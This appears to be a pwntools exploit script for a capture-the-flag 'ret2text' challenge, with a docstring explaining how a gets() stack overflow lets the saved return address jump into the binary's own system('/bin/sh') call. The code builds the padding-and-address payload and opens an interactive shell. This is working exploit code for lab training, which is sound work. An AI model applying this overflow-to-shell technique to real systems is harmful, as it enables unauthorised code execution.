#!/usr/bin/env python3
"""ret2text -- control-flow hijack into the program's own ``system("/bin/sh")``.

Vulnerability
-------------
``main()`` reads into a stack buffer with ``gets()`` (no bounds check).

Chain
-----
``main()`` returns, so the saved return address is overwritten with the address
of the *inside* of ``secure()`` where ``system("/bin/sh")`` is prepared:

    +----------------------------+  <- higher addresses
    | 0x0804863a  (mov [esp], "/bin/sh") |
    +----------------------------+
    | 0x08048641  call system     |
    +----------------------------+
    | 'A' * 0x70 (padding)         |
    +----------------------------+
    | buffer (gets)                |
    +----------------------------+  <- lower addresses

Why 0x70: ``ebp - buf == 0x6c`` in this build (``lea eax, [esp+0x1c]`` with a
16-byte aligned frame), plus 4 bytes of saved ``ebp``.
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import flat, p32  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2text"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)


def build_payload() -> bytes:
    return flat(b"A" * T["offset"], p32(T["ret_to_system_call"]))


def exploit(io) -> None:
    io.sendline(build_payload())
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    targets.assert_target(NAME, elf)
    payload = build_payload()
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, payload)
        return 0
    exploit(pwnkit.start(BIN, args))
    return 0


if __name__ == "__main__":
    sys.exit(main())
